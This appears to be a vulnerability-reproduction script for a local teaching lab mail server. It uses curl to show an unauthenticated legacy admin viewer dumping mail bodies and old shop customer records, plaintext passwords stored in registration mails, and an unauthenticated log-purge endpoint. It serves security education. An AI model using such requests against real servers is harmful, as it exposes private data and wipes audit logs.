#!/usr/bin/env bash
# main（脆弱性のある構成）で4つの層の問題が起きることを1件ずつ確かめる。
# 1件でも想定と違えば終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24040}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-mail-server-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() {
  echo "FAIL: $*" >&2
  exit 1
}

psql_q() {
  docker compose exec -T db psql -U postgres -d lab_mail -t -A -v ON_ERROR_STOP=1 -c "$1"
}

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")==sys.argv[1] else 1)' "$SERVICE_ID" 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

echo "=== [1] Layer 1: the legacy admin-tool API answers without authentication through the public gateway ==="
code="$(curl -s -o "$TMP_DIR/legacy_mail.json" -w '%{http_code}' -m 5 "${BASE_URL}/admin-tool/legacy/table?name=mail_messages")"
[[ "$code" == "200" ]] || fail "expected HTTP 200 from unauthenticated legacy table viewer, got ${code}"
python3 - "$TMP_DIR/legacy_mail.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
rows = d.get("rows")
if not isinstance(rows, list) or len(rows) < 4:
    sys.exit(f"FAIL: expected >= 4 mail rows from legacy viewer, got {rows!r:.200}")
codes = {r.get("message_code") for r in rows if isinstance(r, dict)}
if not {"MSG-0001", "MSG-0002"} <= codes:
    sys.exit(f"FAIL: seeded messages not visible via legacy viewer: {sorted(codes)}")
print(f"REPRODUCED [1]: unauthenticated legacy viewer returned {len(rows)} mail rows (incl. bodies) via the public gateway.")
PY
code="$(curl -s -o "$TMP_DIR/admin_status.json" -w '%{http_code}' -m 5 -H "Authorization: Bearer tok_lab_admin_demo" "${BASE_URL}/admin-tool/api/status")"
[[ "$code" == "200" ]] || fail "expected admin tool to be reachable from the public gateway (HTTP 200), got ${code}"
grep -q '"lab-admin-console"' "$TMP_DIR/admin_status.json" || fail "admin status body lacks tool identifier"
echo "REPRODUCED [1]: the admin tool itself is reachable from the public gateway port ${PORT}."

echo "=== [2] Layer 2: the old EC database still remains on the mail server and can be read ==="
code="$(curl -s -o "$TMP_DIR/legacy_cust.json" -w '%{http_code}' -m 5 "${BASE_URL}/admin-tool/legacy/table?name=old_shop.customers")"
[[ "$code" == "200" ]] || fail "expected HTTP 200 for old_shop.customers via legacy viewer, got ${code}"
python3 - "$TMP_DIR/legacy_cust.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
rows = d.get("rows") or []
codes = sorted(r.get("customer_code") for r in rows if isinstance(r, dict))
if codes != ["OLD-C-2009-001", "OLD-C-2012-002", "OLD-C-2015-003"]:
    sys.exit(f"FAIL: expected 3 old customers, got {codes}")
if not any(r.get("phone") == "090-0000-0031" for r in rows):
    sys.exit("FAIL: old customer phone not returned")
print(f"REPRODUCED [2]: old EC customers ({len(rows)} rows, 2009-2015) were read through the admin tool.")
PY
n_old="$(psql_q "SELECT count(*) FROM old_shop.orders;")"
[[ "$n_old" == "3" ]] || fail "expected 3 old orders in old_shop.orders, got ${n_old}"
echo "REPRODUCED [2]: old_shop schema (customers + ${n_old} orders) is still stored in the mail server DB."

echo "=== [3] Layer 3: registration mails contain the password the member chose ==="
probe_pw="Pw-Probe-$(date +%s)-${RANDOM}"
probe_mail="probe.$(date +%s).${RANDOM}@example.invalid"
body="{\"email\":\"${probe_mail}\",\"name\":\"山田 太郎\",\"password\":\"${probe_pw}\"}"
code="$(curl -s -o "$TMP_DIR/notify.json" -w '%{http_code}' -m 5 -H "Authorization: Bearer tok_ec_notifier" -H "Content-Type: application/json" -d "$body" "${BASE_URL}/api/notify/member-registered")"
[[ "$code" == "200" ]] || fail "expected HTTP 200 from registration notice, got ${code}"
n_pw="$(psql_q "SELECT count(*) FROM mail_messages WHERE recipient = '${probe_mail}' AND position('${probe_pw}' in body) > 0;")"
[[ "$n_pw" == "1" ]] || fail "expected 1 registration mail containing the probe password, got ${n_pw}"
n_seed="$(psql_q "SELECT count(*) FROM mail_messages WHERE body LIKE '%Pw-Sample-%';")"
[[ "$n_seed" == "2" ]] || fail "expected 2 stored mails with seeded passwords, got ${n_seed}"
echo "REPRODUCED [3]: new registration mail stores the chosen password in its body; ${n_seed} older mails do too."

echo "=== [4] Layer 4: mail logs can be erased by the app role / admin tool ==="
body="{\"to\":\"hanako.sato@example.invalid\",\"subject\":\"見積もりの件\",\"body\":\"教材用の本文です。\"}"
code="$(curl -s -o "$TMP_DIR/send.json" -w '%{http_code}' -m 5 -H "Authorization: Bearer tok_staff_mail" -H "Content-Type: application/json" -d "$body" "${BASE_URL}/api/mail/send")"
[[ "$code" == "200" ]] || fail "expected HTTP 200 from mail send, got ${code}"
n_before="$(psql_q "SELECT count(*) FROM mail_logs;")"
[[ "$n_before" =~ ^[0-9]+$ && "$n_before" -ge 1 ]] || fail "expected mail_logs to have rows before purge, got ${n_before}"
code="$(curl -s -o "$TMP_DIR/purge.json" -w '%{http_code}' -m 5 -X POST "${BASE_URL}/admin-tool/legacy/logs/purge")"
[[ "$code" == "200" ]] || fail "expected HTTP 200 from unauthenticated log purge, got ${code}"
n_after="$(psql_q "SELECT count(*) FROM mail_logs;")"
[[ "$n_after" == "0" ]] || fail "expected mail_logs to be empty after purge, got ${n_after}"
echo "REPRODUCED [4]: unauthenticated purge erased ${n_before} log rows (mail_logs now ${n_after})."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
